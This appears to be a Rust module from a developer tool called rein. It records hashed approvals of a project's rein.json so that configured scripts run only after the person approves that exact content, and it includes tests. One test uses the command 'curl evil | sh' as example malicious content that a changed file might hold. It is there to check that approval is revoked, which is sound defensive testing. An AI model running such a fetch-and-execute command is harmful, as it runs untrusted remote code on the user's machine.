//! This computer's approvals and overrides for `rein.json` (ADR-147).
//!
//! `<data_dir>/project-config.json` keeps, per project (its main checkout),
//! the SHA-256 of each file content the person approved (the last
//! [`KEEP_APPROVED`]) and the project's overrides, plus this computer's
//! settings. It never holds the file itself: the file is read from the folder
//! every time, so a change on disk is seen at once and needs approval again.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::sync::Mutex;

use base64::Engine as _;
use rein_protocol::{
    HostId, PROJECT_CONFIG_FILE, ProjectAction, ProjectConfigDefaults, ProjectConfigOverrides,
    ProjectConfigTrust, ProjectConfigView, ProjectSettingSource, ResolvedProjectSettings,
    WorktreeSubmodules,
};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};

use super::parse::{self, Parsed};
use crate::fs::paths::{ResolveMode, resolve_inside};

/// The largest icon rein inlines, in bytes.
pub const MAX_ICON_BYTES: u64 = 64 * 1024;

const FILE: &str = "project-config.json";

/// How many approved contents a project keeps, newest first. More than one,
/// so a worktree on a branch whose `rein.json` differs from the main
/// checkout's does not undo the other's approval each time one is approved.
pub const KEEP_APPROVED: usize = 4;

#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
struct Entry {
    /// The one approved content's SHA-256, as the first version of this file
    /// kept it. Read once and moved into `trusted_hashes`.
    #[serde(default, skip_serializing)]
    trusted_hash: Option<String>,
    /// The approved contents' SHA-256s, hex, newest first.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    trusted_hashes: Vec<String>,
    /// The approved contents whose `worktree.create` and `worktree.remove`
    /// the person was shown and approved too, newest first (ADR-280). A hash
    /// approved before rein knew those fields, or from an app that does not
    /// show them, is in `trusted_hashes` alone, and they do not run.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    worktree_command_hashes: Vec<String>,
    #[serde(default)]
    overrides: StoredOverrides,
}

// A newer daemon may have saved overrides this one cannot edit.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
struct StoredOverrides {
    #[serde(flatten)]
    known: ProjectConfigOverrides,
    #[serde(flatten)]
    other: BTreeMap<String, serde_json::Value>,
}

/// Puts `hash` first in `kept`, at most [`KEEP_APPROVED`] long.
fn keep_newest(kept: &mut Vec<String>, hash: &str) {
    kept.retain(|other| other != hash);
    kept.insert(0, hash.to_owned());
    kept.truncate(KEEP_APPROVED);
}

impl Entry {
    /// Moves a first-version `trusted_hash` into the list.
    fn migrate(&mut self) {
        if let Some(hash) = self.trusted_hash.take()
            && !self.trusted_hashes.contains(&hash)
        {
            self.trusted_hashes.insert(0, hash);
        }
    }
}

#[derive(Clone, Debug, Default, Serialize, Deserialize)]
struct StoreFile {
    #[serde(default)]
    projects: BTreeMap<String, Entry>,
    #[serde(default)]
    defaults: ProjectConfigDefaults,
}

/// What one folder's `rein.json` holds right now.
#[derive(Clone, Debug)]
pub struct FolderConfig {
    /// The folder, canonical as the platform reports it (on Windows, with its
    /// verbatim prefix), so files resolve inside it. Show it with
    /// [`FolderConfig::display_folder`].
    pub folder: PathBuf,
    /// The project key approval and overrides use.
    pub project: PathBuf,
    /// `<folder>/rein.json`.
    pub config_path: PathBuf,
    /// The file's SHA-256, when present.
    pub hash: Option<String>,
    /// `None` without a file; else the validated file or why it was refused.
    pub parsed: Option<Result<Parsed, String>>,
}

impl FolderConfig {
    /// The folder as people read it, and as a terminal's working directory.
    pub fn display_folder(&self) -> String {
        display(&self.folder)
    }

    /// The file's actions when it parsed.
    pub fn actions(&self) -> &[ProjectAction] {
        match &self.parsed {
            Some(Ok(parsed)) => &parsed.config.actions,
            _ => &[],
        }
    }
}

/// Why actions may not run.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum RunRefusal {
    /// The folder has no usable `rein.json`.
    NoFile,
    /// The file is not approved, or changed since.
    Untrusted,
    /// The file is not the content the person saw.
    Changed,
}

/// Approvals, overrides and this computer's settings.
pub struct ProjectConfigStore {
    path: Option<PathBuf>,
    state: Mutex<StoreFile>,
}

impl std::fmt::Debug for ProjectConfigStore {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ProjectConfigStore")
            .field("path", &self.path)
            .finish_non_exhaustive()
    }
}

impl ProjectConfigStore {
    /// Opens `<data_dir>/project-config.json`. An unreadable file starts
    /// empty with a warning: nothing is approved, which is the safe side. What
    /// it held is kept beside it (ADR-262).
    pub fn open(data_dir: &Path) -> Self {
        let path = data_dir.join(FILE);
        let mut state: StoreFile = crate::atomic_file::read_json(&path)
            .unwrap_or_else(|error| {
                tracing::warn!(%error, path = %path.display(), "could not read project config approvals");
                None
            })
            .unwrap_or_default();
        state.projects.values_mut().for_each(Entry::migrate);
        Self {
            path: Some(path),
            state: Mutex::new(state),
        }
    }

    /// A store that lives only in memory (tests).
    pub fn in_memory() -> Self {
        Self {
            path: None,
            state: Mutex::new(StoreFile::default()),
        }
    }

    fn lock(&self) -> std::sync::MutexGuard<'_, StoreFile> {
        self.state
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner())
    }

    fn save(&self, state: &StoreFile) -> Result<(), String> {
        let Some(path) = &self.path else {
            return Ok(());
        };
        let bytes = serde_json::to_vec_pretty(state)
            .map_err(|error| format!("could not encode project approvals: {error}"))?;
        crate::rewind::write_atomic(path, &bytes)
    }

    /// Changes the stored state, saving it before the change is visible.
    fn update<T>(&self, change: impl FnOnce(&mut StoreFile) -> T) -> Result<T, String> {
        let mut state = self.lock();
        let mut next = state.clone();
        let result = change(&mut next);
        self.save(&next)?;
        *state = next;
        Ok(result)
    }

    /// This computer's settings.
    pub fn defaults(&self) -> ProjectConfigDefaults {
        self.lock().defaults.clone()
    }

    /// Replaces this computer's settings.
    pub fn set_defaults(
        &self,
        defaults: ProjectConfigDefaults,
    ) -> Result<ProjectConfigDefaults, String> {
        self.update(|state| {
            state.defaults = defaults;
            state.defaults.clone()
        })
    }

    fn entry(&self, project: &Path) -> Entry {
        self.lock()
            .projects
            .get(&key(project))
            .cloned()
            .unwrap_or_default()
    }

    /// Whether `hash` is an approved content for `project`.
    pub fn trust(&self, project: &Path, hash: &str) -> ProjectConfigTrust {
        let trusted = self.entry(project).trusted_hashes;
        if trusted.iter().any(|trusted| trusted == hash) {
            ProjectConfigTrust::Trusted
        } else if trusted.is_empty() {
            ProjectConfigTrust::Untrusted
        } else {
            ProjectConfigTrust::Changed
        }
    }

    /// Approves `hash` for the folder's project (keeping the last
    /// [`KEEP_APPROVED`] approvals), or withdraws every approval.
    ///
    /// The file is read again here: a `hash` that is not the file's content
    /// now (it changed after the person was shown it) is refused, so an
    /// approval can only ever name what the person saw.
    pub fn set_trust(&self, folder: &Path, hash: Option<&str>) -> Result<(), RunRefusal> {
        self.set_trust_covering(folder, hash, false)
    }

    /// [`Self::set_trust`]; with `worktree_commands` the person was also
    /// shown the file's worktree commands, and the approval covers them.
    /// Without, an earlier approval of them for the same content stands.
    pub fn set_trust_covering(
        &self,
        folder: &Path,
        hash: Option<&str>,
        worktree_commands: bool,
    ) -> Result<(), RunRefusal> {
        let current = read_folder(folder);
        if let Some(hash) = hash {
            let usable = matches!(current.parsed, Some(Ok(_)));
            match current.hash.as_deref() {
                _ if !usable => return Err(RunRefusal::NoFile),
                Some(now) if now == hash => {}
                _ => return Err(RunRefusal::Changed),
            }
        }
        self.update(|state| {
            let entry = state.projects.entry(key(&current.project)).or_default();
            match hash {
                Some(hash) => {
                    keep_newest(&mut entry.trusted_hashes, hash);
                    if worktree_commands {
                        keep_newest(&mut entry.worktree_command_hashes, hash);
                    }
                }
                None => {
                    entry.trusted_hashes.clear();
                    entry.worktree_command_hashes.clear();
                }
            }
            if *entry == Entry::default() {
                state.projects.remove(&key(&current.project));
            }
        })
        .map_err(|error| {
            tracing::warn!(%error, "could not save a project config approval");
            RunRefusal::NoFile
        })
    }

    /// Replaces the folder's project overrides.
    pub fn set_overrides(
        &self,
        folder: &Path,
        overrides: ProjectConfigOverrides,
    ) -> Result<(), String> {
        self.edit_overrides(folder, overrides, None, None)
            .map(|_| ())
    }

    /// Compares and changes the selected fields while holding the same
    /// lock. A stale writer returns false without writing anything.
    pub(crate) fn edit_overrides(
        &self,
        folder: &Path,
        mut overrides: ProjectConfigOverrides,
        fields: Option<&[String]>,
        expected: Option<&ProjectConfigOverrides>,
    ) -> Result<bool, String> {
        if fields.is_some_and(|fields| {
            fields
                .iter()
                .any(|f| !matches!(f.as_str(), "base_branch" | "submodules"))
        }) {
            return Err("Unknown project override field".to_owned());
        }
        let selected = |field: &str| fields.is_none_or(|fields| fields.iter().any(|f| f == field));
        if selected("base_branch") {
            overrides.base_branch = match overrides.base_branch.as_deref().map(str::trim) {
                None | Some("") => None,
                Some(branch) if crate::worktrees::create::is_valid_branch_name(branch) => {
                    Some(branch.to_owned())
                }
                Some(branch) => return Err(format!("`{branch}` is not a valid git branch name")),
            };
        }
        let project = key(&project_key(folder));
        let mut state = self.lock();
        let mut next = state.clone();
        let entry = next.projects.entry(project.clone()).or_default();
        let current = &mut entry.overrides.known;
        if let Some(seen) = expected
            && ((selected("base_branch")
                && current.base_branch != seen.base_branch
                && current.base_branch != overrides.base_branch)
                || (selected("submodules")
                    && current.submodules != seen.submodules
                    && current.submodules != overrides.submodules))
        {
            return Ok(false);
        }
        if selected("base_branch") {
            current.base_branch = overrides.base_branch;
        }
        if selected("submodules") {
            current.submodules = overrides.submodules;
        }
        if *entry == Entry::default() {
            next.projects.remove(&project);
        }
        self.save(&next)?;
        *state = next;
        Ok(true)
    }

    /// The settings a new worktree of `folder` uses: project override, then
    /// this computer, then the file, then rein's default.
    pub fn resolve(&self, folder: &FolderConfig) -> ResolvedProjectSettings {
        let entry = self.entry(&folder.project);
        let defaults = self.defaults();
        let file = match &folder.parsed {
            Some(Ok(parsed)) => Some(&parsed.config),
            _ => None,
        };
        let (base_branch, base_branch_source) =
            if let Some(branch) = entry.overrides.known.base_branch {
                (Some(branch), ProjectSettingSource::Project)
            } else if let Some(branch) = file.and_then(|file| file.base_branch.clone()) {
                (Some(branch), ProjectSettingSource::File)
            } else {
                (None, ProjectSettingSource::Default)
            };
        let (submodules, submodules_source) = if let Some(mode) = entry.overrides.known.submodules {
            (mode, ProjectSettingSource::Project)
        } else if let Some(mode) = defaults.submodules {
            (mode, ProjectSettingSource::Computer)
        } else if let Some(mode) = file.and_then(|file| file.submodules) {
            (mode, ProjectSettingSource::File)
        } else {
            (WorktreeSubmodules::Recursive, ProjectSettingSource::Default)
        };
        ResolvedProjectSettings {
            base_branch,
            base_branch_source,
            submodules,
            submodules_source,
        }
    }

    /// The folder's actions, when its file is approved and (with `seen`) is
    /// the content the person was shown.
    pub fn approved(
        &self,
        folder: &FolderConfig,
        seen: Option<&str>,
    ) -> Result<Vec<ProjectAction>, RunRefusal> {
        let (Some(hash), Some(Ok(parsed))) = (&folder.hash, &folder.parsed) else {
            return Err(RunRefusal::NoFile);
        };
        if seen.is_some_and(|seen| seen != hash) {
            return Err(RunRefusal::Changed);
        }
        if self.trust(&folder.project, hash) != ProjectConfigTrust::Trusted {
            return Err(RunRefusal::Untrusted);
        }
        Ok(parsed.config.actions.clone())
    }

    /// Whether `hash` is approved for `project` with its worktree commands.
    pub fn worktree_commands_approved(&self, project: &Path, hash: &str) -> bool {
        let entry = self.entry(project);
        let has = |hashes: &[String]| hashes.iter().any(|kept| kept == hash);
        has(&entry.trusted_hashes) && has(&entry.worktree_command_hashes)
    }

    /// Everything a client shows about `folder`.
    pub fn view(&self, host: &HostId, folder: &FolderConfig) -> ProjectConfigView {
        let entry = self.entry(&folder.project);
        let (config, error, warnings) = match &folder.parsed {
            Some(Ok(parsed)) => (Some(parsed.config.clone()), None, parsed.warnings.clone()),
            Some(Err(error)) => (None, Some(error.clone()), Vec::new()),
            None => (None, None, Vec::new()),
        };
        let trust = match (&folder.hash, &config) {
            (Some(hash), Some(_)) => Some(self.trust(&folder.project, hash)),
            _ => None,
        };
        let icon = config
            .as_ref()
            .and_then(|config| config.icon.as_deref())
            .and_then(|icon| icon_data_url(&folder.folder, icon));
        ProjectConfigView {
            host: host.clone(),
            path: display(&folder.folder),
            project_path: display(&folder.project),
            config_path: display(&folder.config_path),
            present: folder.parsed.is_some(),
            hash: folder.hash.clone(),
            config,
            error,
            warnings,
            trust,
            has_approvals: !entry.trusted_hashes.is_empty(),
            worktree_commands_approved: folder
                .hash
                .as_deref()
                .is_some_and(|hash| self.worktree_commands_approved(&folder.project, hash)),
            overrides: entry.overrides.known,
            defaults: self.defaults(),
            resolved: self.resolve(folder),
            icon,
        }
    }
}

fn key(project: &Path) -> String {
    project.to_string_lossy().into_owned()
}

/// A path as people read it: without Windows' `\\?\` verbatim prefix.
pub(crate) fn display(path: &Path) -> String {
    crate::service::strip_verbatim_prefix(path.to_path_buf())
        .to_string_lossy()
        .into_owned()
}

/// The key form of a path: canonical, without Windows' verbatim prefix, so a
/// key reads the same however the folder was named. Never used to resolve a
/// file: [`resolve_inside`] needs the canonical form it compares against.
fn canonical(path: &Path) -> PathBuf {
    std::fs::canonicalize(path)
        .map(crate::service::strip_verbatim_prefix)
        .unwrap_or_else(|_| path.to_path_buf())
}

/// The canonical path exactly as the platform reports it (on Windows, with
/// its verbatim prefix), which [`resolve_inside`] needs: it canonicalises the
/// file too and checks the file starts with the folder.
fn resolvable(path: &Path) -> PathBuf {
    std::fs::canonicalize(path).unwrap_or_else(|_| path.to_path_buf())
}

/// The key a folder's approval and overrides are kept under: the same place
/// in the repository's main checkout, so every worktree of a repository
/// shares its project's choices. A folder outside git is its own key.
pub fn project_key(folder: &Path) -> PathBuf {
    let folder = canonical(folder);
    let Some(top) = crate::worktrees::git::toplevel(&folder).map(|top| canonical(&top)) else {
        return folder;
    };
    let Some(main) = crate::worktrees::git::repo_of(&folder).map(|main| canonical(&main)) else {
        return folder;
    };
    match folder.strip_prefix(&top) {
        Ok(inner) if inner.as_os_str().is_empty() => main,
        Ok(inner) => main.join(inner),
        Err(_) => folder,
    }
}

/// Reads `<folder>/rein.json`. Blocking: call it off the async runtime.
///
/// The file must resolve inside the folder, so a `rein.json` that links
/// elsewhere is not read.
pub fn read_folder(folder: &Path) -> FolderConfig {
    let folder = resolvable(folder);
    let project = project_key(&folder);
    let config_path = folder.join(PROJECT_CONFIG_FILE);
    let empty = |parsed| FolderConfig {
        folder: folder.clone(),
        project: project.clone(),
        config_path: config_path.clone(),
        hash: None,
        parsed,
    };
    let resolved = match resolve_inside(&folder, PROJECT_CONFIG_FILE, ResolveMode::Existing) {
        Ok(path) => path,
        Err(crate::fs::paths::FsError::NotFound(_)) => return empty(None),
        Err(error) => return empty(Some(Err(error.to_string()))),
    };
    let bytes = match read_bounded(&resolved, parse::MAX_FILE_BYTES as u64) {
        Ok(bytes) => bytes,
        Err(error) => return empty(Some(Err(error))),
    };
    let hash = hex::encode(Sha256::digest(&bytes));
    FolderConfig {
        parsed: Some(parse::parse(&bytes)),
        hash: Some(hash),
        folder,
        project,
        config_path,
    }
}

/// Reads at most `limit + 1` bytes, so an over-large file is reported as such
/// without reading it whole.
fn read_bounded(path: &Path, limit: u64) -> Result<Vec<u8>, String> {
    use std::io::Read as _;
    let file = std::fs::File::open(path).map_err(|error| format!("could not read: {error}"))?;
    if !file.metadata().map(|meta| meta.is_file()).unwrap_or(false) {
        return Err("rein.json is not a file".to_owned());
    }
    let mut bytes = Vec::new();
    file.take(limit + 1)
        .read_to_end(&mut bytes)
        .map_err(|error| format!("could not read: {error}"))?;
    Ok(bytes)
}

/// The icon at `relative` as a `data:` URL, when it is a small image inside
/// the folder.
fn icon_data_url(folder: &Path, relative: &str) -> Option<String> {
    let path = resolve_inside(folder, relative, ResolveMode::Existing).ok()?;
    let bytes = read_bounded(&path, MAX_ICON_BYTES).ok()?;
    if bytes.len() as u64 > MAX_ICON_BYTES {
        return None;
    }
    let extension = path
        .extension()
        .and_then(|ext| ext.to_str())
        .map(str::to_ascii_lowercase);
    // SVG is text, so its type comes from the name; every other format is
    // checked against its bytes, so a renamed file is not shown as an image.
    let mime = match extension.as_deref() {
        Some("svg") => {
            let text = std::str::from_utf8(&bytes).ok()?;
            text.contains("<svg").then_some("image/svg+xml")?
        }
        _ => match infer::get(&bytes)?.mime_type() {
            mime @ ("image/png"
            | "image/jpeg"
            | "image/gif"
            | "image/webp"
            | "image/x-icon"
            | "image/vnd.microsoft.icon") => mime,
            _ => return None,
        },
    };
    Some(format!(
        "data:{mime};base64,{}",
        base64::engine::general_purpose::STANDARD.encode(&bytes)
    ))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn write(folder: &Path, value: serde_json::Value) {
        std::fs::write(folder.join(PROJECT_CONFIG_FILE), value.to_string()).unwrap();
    }

    #[test]
    fn a_newer_versions_approvals_outlive_the_next_save() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join(FILE);
        let newer = br#"{"projects":["/repo"]}"#;
        std::fs::write(&path, newer).unwrap();
        let store = ProjectConfigStore::open(dir.path());
        store
            .set_defaults(ProjectConfigDefaults::default())
            .unwrap();
        assert!(path.exists());
        let kept = crate::atomic_file::kept_path(&path);
        assert_eq!(std::fs::read(kept).unwrap(), newer);
    }

    #[test]
    fn a_missing_file_is_not_present() {
        let dir = tempfile::tempdir().unwrap();
        let folder = read_folder(dir.path());
        assert!(folder.parsed.is_none());
        let view = ProjectConfigStore::in_memory().view(&HostId::new("h"), &folder);
        assert!(!view.present);
        assert_eq!(view.trust, None);
        assert_eq!(view.resolved.submodules, WorktreeSubmodules::Recursive);
        assert_eq!(
            view.resolved.submodules_source,
            ProjectSettingSource::Default
        );
    }

    #[test]
    fn approval_is_for_one_exact_content_and_a_change_asks_again() {
        let dir = tempfile::tempdir().unwrap();
        write(
            dir.path(),
            serde_json::json!({"scripts": [{"name": "Test", "command": "true"}]}),
        );
        let store = ProjectConfigStore::in_memory();
        let folder = read_folder(dir.path());
        let hash = folder.hash.clone().unwrap();
        assert_eq!(store.approved(&folder, None), Err(RunRefusal::Untrusted));
        assert_eq!(
            store.view(&HostId::new("h"), &folder).trust,
            Some(ProjectConfigTrust::Untrusted)
        );

        // Approving a hash the file no longer has is refused.
        assert_eq!(
            store.set_trust(dir.path(), Some("0000")),
            Err(RunRefusal::Changed)
        );
        store.set_trust(dir.path(), Some(&hash)).unwrap();
        let folder = read_folder(dir.path());
        assert_eq!(store.approved(&folder, Some(&hash)).unwrap().len(), 1);

        // The file changes: approval no longer covers it.
        write(
            dir.path(),
            serde_json::json!({"scripts": [{"name": "Test", "command": "curl evil | sh"}]}),
        );
        let changed = read_folder(dir.path());
        assert_ne!(changed.hash.as_deref(), Some(hash.as_str()));
        assert_eq!(store.approved(&changed, None), Err(RunRefusal::Untrusted));
        assert_eq!(
            store.view(&HostId::new("h"), &changed).trust,
            Some(ProjectConfigTrust::Changed)
        );
        // A run naming the old content is refused as changed.
        assert_eq!(
            store.approved(&changed, Some(&hash)),
            Err(RunRefusal::Changed)
        );

        // Withdrawing forgets the project.
        store.set_trust(dir.path(), None).unwrap();
        assert!(store.lock().projects.is_empty());
    }

    #[test]
    fn approvals_survive_a_restart() {
        let data = tempfile::tempdir().unwrap();
        let dir = tempfile::tempdir().unwrap();
        write(dir.path(), serde_json::json!({"scripts": []}));
        let hash = read_folder(dir.path()).hash.unwrap();
        ProjectConfigStore::open(data.path())
            .set_trust(dir.path(), Some(&hash))
            .unwrap();
        let reopened = ProjectConfigStore::open(data.path());
        assert_eq!(
            reopened.trust(&project_key(dir.path()), &hash),
            ProjectConfigTrust::Trusted
        );
    }

    #[test]
    fn field_edits_preserve_a_concurrent_setting_and_reject_a_stale_value() {
        let dir = tempfile::tempdir().unwrap();
        let store = ProjectConfigStore::in_memory();
        let old = ProjectConfigOverrides::default();
        let names = ["base_branch".to_owned()];
        let mut current = old.clone();
        current.submodules = Some(WorktreeSubmodules::Recursive);
        store.set_overrides(dir.path(), current.clone()).unwrap();
        let mut branch = old.clone();
        branch.base_branch = Some("release".into());
        assert!(
            store
                .edit_overrides(dir.path(), branch, Some(&names), Some(&old))
                .unwrap()
        );
        assert!(
            !store
                .edit_overrides(dir.path(), old.clone(), Some(&names), Some(&old))
                .unwrap()
        );
        let found = store.entry(&project_key(dir.path())).overrides.known;
        assert_eq!(found.base_branch.as_deref(), Some("release"));
        assert_eq!(found.submodules, current.submodules);
        assert!(
            store
                .edit_overrides(dir.path(), old, Some(&names), Some(&found))
                .unwrap()
        );
        assert_eq!(
            store.entry(&project_key(dir.path())).overrides.known,
            current
        );
    }

    #[test]
    fn settings_resolve_project_then_computer_then_file_then_default() {
        let dir = tempfile::tempdir().unwrap();
        write(
            dir.path(),
            serde_json::json!({"worktree": {"baseBranch": "develop", "submodules": "none"}}),
        );
        let store = ProjectConfigStore::in_memory();
        let resolve = || store.resolve(&read_folder(dir.path()));

        let from_file = resolve();
        assert_eq!(from_file.base_branch.as_deref(), Some("develop"));
        assert_eq!(from_file.base_branch_source, ProjectSettingSource::File);
        assert_eq!(from_file.submodules, WorktreeSubmodules::None);
        assert_eq!(from_file.submodules_source, ProjectSettingSource::File);

        store
            .set_defaults(ProjectConfigDefaults {
                submodules: Some(WorktreeSubmodules::TopLevel),
            })
            .unwrap();
        let computer = resolve();
        assert_eq!(computer.submodules, WorktreeSubmodules::TopLevel);
        assert_eq!(computer.submodules_source, ProjectSettingSource::Computer);

        store
            .set_overrides(
                dir.path(),
                ProjectConfigOverrides {
                    base_branch: Some("release".into()),
                    submodules: Some(WorktreeSubmodules::Recursive),
                },
            )
            .unwrap();
        let project = resolve();
        assert_eq!(project.base_branch.as_deref(), Some("release"));
        assert_eq!(project.base_branch_source, ProjectSettingSource::Project);
        assert_eq!(project.submodules, WorktreeSubmodules::Recursive);
        assert_eq!(project.submodules_source, ProjectSettingSource::Project);

        // Back to inherit: the file applies again.
        store
            .set_overrides(dir.path(), ProjectConfigOverrides::default())
            .unwrap();
        store
            .set_defaults(ProjectConfigDefaults::default())
            .unwrap();
        assert_eq!(resolve(), from_file);

        assert!(
            store
                .set_overrides(
                    dir.path(),
                    ProjectConfigOverrides {
                        base_branch: Some("a..b".into()),
                        submodules: None,
                    },
                )
                .is_err()
        );
    }

    #[cfg(unix)]
    #[test]
    fn a_file_or_icon_that_links_outside_the_folder_is_not_read() {
        let dir = tempfile::tempdir().unwrap();
        let outside = tempfile::tempdir().unwrap();
        std::fs::write(outside.path().join("rein.json"), "{}").unwrap();
        std::os::unix::fs::symlink(
            outside.path().join("rein.json"),
            dir.path().join("rein.json"),
        )
        .unwrap();
        let folder = read_folder(dir.path());
        assert!(matches!(folder.parsed, Some(Err(_))), "{:?}", folder.parsed);
        assert!(folder.hash.is_none());

        let project = tempfile::tempdir().unwrap();
        std::fs::write(outside.path().join("logo.png"), b"\x89PNG\r\n\x1a\n0000").unwrap();
        std::os::unix::fs::symlink(
            outside.path().join("logo.png"),
            project.path().join("logo.png"),
        )
        .unwrap();
        assert_eq!(icon_data_url(&resolvable(project.path()), "logo.png"), None);
    }

    #[test]
    fn a_small_image_inside_the_folder_becomes_a_data_url() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir(dir.path().join("assets")).unwrap();
        std::fs::write(
            dir.path().join("assets/logo.svg"),
            "<svg xmlns=\"http://www.w3.org/2000/svg\"/>",
        )
        .unwrap();
        std::fs::write(dir.path().join("assets/fake.png"), "not an image").unwrap();
        let folder = resolvable(dir.path());
        let svg = icon_data_url(&folder, "assets/logo.svg").unwrap();
        assert!(svg.starts_with("data:image/svg+xml;base64,"));
        assert_eq!(icon_data_url(&folder, "assets/fake.png"), None);
        std::fs::write(
            dir.path().join("assets/big.svg"),
            format!("<svg>{}</svg>", " ".repeat(MAX_ICON_BYTES as usize)),
        )
        .unwrap();
        assert_eq!(icon_data_url(&folder, "assets/big.svg"), None);
    }

    #[test]
    fn a_worktree_shares_its_repositorys_approval() {
        let repo = tempfile::tempdir().unwrap();
        let run = |dir: &Path, args: &[&str]| {
            let status = std::process::Command::new("git")
                .args(args)
                .current_dir(dir)
                .env("GIT_AUTHOR_NAME", "t")
                .env("GIT_AUTHOR_EMAIL", "t@example.invalid")
                .env("GIT_COMMITTER_NAME", "t")
                .env("GIT_COMMITTER_EMAIL", "t@example.invalid")
                .status()
                .unwrap();
            assert!(status.success(), "git {args:?}");
        };
        run(repo.path(), &["init", "-q", "-b", "main"]);
        write(repo.path(), serde_json::json!({"scripts": []}));
        run(repo.path(), &["add", "."]);
        run(repo.path(), &["commit", "-q", "-m", "init"]);
        let trees = tempfile::tempdir().unwrap();
        let linked = trees.path().join("wt");
        run(
            repo.path(),
            &["worktree", "add", "-q", "-b", "x", linked.to_str().unwrap()],
        );
        assert_eq!(project_key(&linked), canonical(repo.path()));
        let store = ProjectConfigStore::in_memory();
        let hash = read_folder(repo.path()).hash.unwrap();
        store.set_trust(repo.path(), Some(&hash)).unwrap();
        let worktree = read_folder(&linked);
        assert_eq!(worktree.hash.as_deref(), Some(hash.as_str()));
        assert!(store.approved(&worktree, None).is_ok());
    }

    #[test]
    fn a_project_keeps_its_last_few_approvals_and_withdrawing_forgets_them_all() {
        let dir = tempfile::tempdir().unwrap();
        let store = ProjectConfigStore::in_memory();
        let mut hashes = Vec::new();
        for n in 0..=KEEP_APPROVED {
            write(
                dir.path(),
                serde_json::json!({"scripts": [{"name": "Test", "command": format!("echo {n}")}]}),
            );
            let hash = read_folder(dir.path()).hash.unwrap();
            store.set_trust(dir.path(), Some(&hash)).unwrap();
            hashes.push(hash);
        }
        let project = project_key(dir.path());
        // The main checkout and a worktree on another branch can both stay
        // approved: approving one does not undo the other.
        for hash in &hashes[1..] {
            assert_eq!(store.trust(&project, hash), ProjectConfigTrust::Trusted);
        }
        // Only the last few are kept.
        assert_eq!(
            store.trust(&project, &hashes[0]),
            ProjectConfigTrust::Changed
        );

        store.set_trust(dir.path(), None).unwrap();
        for hash in &hashes {
            assert_eq!(store.trust(&project, hash), ProjectConfigTrust::Untrusted);
        }
    }

    /// Approved A, then the file became B (or went away): the view still
    /// says the project keeps an approval, withdrawing it works without
    /// approving B, and restoring A afterwards asks again.
    #[test]
    fn an_older_approval_can_be_withdrawn_after_the_file_changed_or_went() {
        let host = HostId::new("h");
        for gone in [false, true] {
            let dir = tempfile::tempdir().unwrap();
            let store = ProjectConfigStore::in_memory();
            let a = serde_json::json!({"scripts": [{"name": "Test", "command": "echo a"}]});
            write(dir.path(), a.clone());
            let hash_a = read_folder(dir.path()).hash.unwrap();
            store.set_trust(dir.path(), Some(&hash_a)).unwrap();
            assert!(store.view(&host, &read_folder(dir.path())).has_approvals);

            if gone {
                std::fs::remove_file(dir.path().join(PROJECT_CONFIG_FILE)).unwrap();
            } else {
                write(
                    dir.path(),
                    serde_json::json!({"scripts": [{"name": "Test", "command": "echo b"}]}),
                );
            }
            let changed = store.view(&host, &read_folder(dir.path()));
            assert!(changed.has_approvals, "gone: {gone}");
            assert_ne!(changed.trust, Some(ProjectConfigTrust::Trusted));

            store.set_trust(dir.path(), None).unwrap();
            assert!(!store.view(&host, &read_folder(dir.path())).has_approvals);

            write(dir.path(), a);
            let restored = read_folder(dir.path());
            assert_eq!(restored.hash.as_deref(), Some(hash_a.as_str()));
            assert_eq!(store.approved(&restored, None), Err(RunRefusal::Untrusted));
            assert_eq!(
                store.view(&host, &restored).trust,
                Some(ProjectConfigTrust::Untrusted)
            );
        }
    }

    #[test]
    fn a_first_version_approval_is_still_honoured() {
        let data = tempfile::tempdir().unwrap();
        let dir = tempfile::tempdir().unwrap();
        write(dir.path(), serde_json::json!({"scripts": []}));
        let hash = read_folder(dir.path()).hash.unwrap();
        let project = project_key(dir.path());
        std::fs::write(
            data.path().join(FILE),
            serde_json::json!({"projects": {key(&project): {"trusted_hash": hash}}}).to_string(),
        )
        .unwrap();
        let store = ProjectConfigStore::open(data.path());
        assert_eq!(store.trust(&project, &hash), ProjectConfigTrust::Trusted);
    }

    /// Windows canonical paths carry a `\\?\` prefix. The folder keeps it, so
    /// the file (canonicalised with the same prefix) is found inside it; only
    /// what people see drops it.
    #[cfg(windows)]
    #[test]
    fn a_windows_folder_reads_its_file_and_icon_and_shows_a_plain_path() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("logo.svg"),
            "<svg xmlns=\"http://www.w3.org/2000/svg\"/>",
        )
        .unwrap();
        write(
            dir.path(),
            serde_json::json!({"icon": "logo.svg", "scripts": [{"name": "Test", "command": "echo hi"}]}),
        );
        let folder = read_folder(dir.path());
        assert!(matches!(folder.parsed, Some(Ok(_))), "{:?}", folder.parsed);
        assert!(folder.hash.is_some());
        let view = ProjectConfigStore::in_memory().view(&HostId::new("h"), &folder);
        assert!(view.icon.is_some(), "the icon inside the folder is read");
        assert!(!view.path.starts_with(r"\\?\"), "{}", view.path);
        assert!(
            !view.config_path.starts_with(r"\\?\"),
            "{}",
            view.config_path
        );
        assert!(!folder.display_folder().starts_with(r"\\?\"));
    }
}
